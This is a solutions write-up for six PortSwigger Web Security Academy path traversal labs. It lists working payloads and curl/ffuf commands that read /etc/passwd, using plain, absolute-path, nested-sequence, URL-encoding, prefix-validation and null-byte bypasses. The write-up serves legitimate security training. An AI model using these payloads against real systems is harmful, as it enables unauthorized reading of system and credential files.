<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/file-path-traversal/lab-simple):<br>File path traversal, simple case

</summary>

***This lab contains a path traversal vulnerability in the display of product images.<br>To solve the lab, retrieve the contents of the /etc/passwd file.***

- Solution

    1. Upon viewing the source code, we come across this.
        ```html
        <section class="container-list-tiles">
            <div>
                <img src="/image?filename=38.jpg">
                <h3>Six Pack Beer Belt</h3>
                <img src="/resources/images/rating3.png">
                $69.42
                <a class="button" href="/product?productId=1">View details</a>
            </div>
        ```
        
        After inspecting `/product?productId=` and `/image?filename=38.jpg`<br>
        we see that, the correct parameter to investigate it's the latter.

    2. When using the browser to get the contents of the crafted URL<br>
      `https://uuid.web-security-academy.net/image?filename=../../../etc/passwd`<br>
      we get *the image ^URL^ cannot be displayed, because it contains errors.*<br>
      When using `curl` to view we got the contents thus pass the lab.
        ```bash
        curl "https://uuid.web-security-academy.net/image?filename=../../../etc/passwd"
        ```

</details>


<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/file-path-traversal/lab-absolute-path-bypass):<br>File path traversal, traversal sequences blocked with absolute path bypass

</summary>

***This lab contains a [path traversal](https://portswigger.net/web-security/file-path-traversal) vulnerability in the display of product images.<br>The application blocks traversal sequences but treats the supplied filename as being relative to a default working directory.<br>To solve the lab, retrieve the contents of the `/etc/passwd` file.***

- Solution

    1. Launch lab and Inspect the requests made. Notice parameters like `/image?filename=36.jpg` found in `mitmproxy`.
    3. Change it to `image?filename=/etc/passwd`.
    4. Firefox displays an error: *`The image "https://uuid.web-security-academy.net/image?filename=/etc/passwd" cannot be displayed because it contains errors.`*
    5. To view "errors" do, `curl "https://uuid.web-security-academy.net/image?filename=/etc/passwd"`

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/file-path-traversal/lab-sequences-stripped-non-recursively):<br>File path traversal, traversal sequences stripped non-recursively

</summary>

***This lab contains a [path traversal](https://portswigger.net/web-security/file-path-traversal) vulnerability in the display of product images.<br> The application strips path traversal sequences from the user-supplied filename before using it.<br>To solve the lab, retrieve the contents of the `/etc/passwd` file.*** 

- Solution

    1. Launch lab and Inspect the requests made. Notice parameters like `/image?filename=36.jpg` found in `mitmproxy`.
    3. Change it to `image?filename=....//....//....//etc/passwd`.
    4. Firefox displays an error: *`The image "https://uuid.web-security-academy.net/image?filename=....//....//....//etc/passwd" cannot be displayed because it contains errors.`*
    5. To view "errors" do, `curl "https://uuid.web-security-academy.net/image?filename=....//....//....//etc/passwd"`

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/file-path-traversal/lab-superfluous-url-decode):<br>File path traversal, traversal sequences stripped with superfluous URL-decode

</summary>

***This lab contains a [path traversal](https://portswigger.net/web-security/file-path-traversal) vulnerability in the display of product images.<br>The application blocks input containing path traversal sequences. It then performs a URL-decode of the input before using it.<br>To solve the lab, retrieve the contents of the `/etc/passwd` file.***

- Solution 

    1. Use the predefined [payload](https://github.com/1N3/IntruderPayloads/blob/master/FuzzLists/traversal.txt) for fuzzing path traversal.
    2. ffuf
        ```sh
        ffuf -u "https://uuid.web-security-academy.net/image?filename=FUZZ" -w traversal.txt -c
        ```
    3. `curl` an URL that is `200` matched.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/file-path-traversal/lab-validate-start-of-path):<br>File path traversal, validation of start of path

</summary>

***This lab contains a [path traversal](https://portswigger.net/web-security/file-path-traversal) vulnerability in the display of product images.<br>The application transmits the full file path via a request parameter, and validates that the supplied path starts with the expected folder.<br>To solve the lab, retrieve the contents of the `/etc/passwd` file.***

- Solution

    1. Change `/image?filename=/var/www/images/37.jpg` to `/image?filename=/var/www/images/../../../etc/passwd`

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/file-path-traversal/lab-validate-file-extension-null-byte-bypass):<br>File path traversal, validation of file extension with null byte bypass

</summary>

***This lab contains a [path traversal](https://portswigger.net/web-security/file-path-traversal) vulnerability in the display of product images.<br><The application validates that the supplied filename ends with the expected file extension.<br>To solve the lab, retrieve the contents of the `/etc/passwd` file.***

- Solution

    1. Change `/image?filename=22.jpg` to `/image?filename=../../../etc/passwd%00.jpg`

</details>
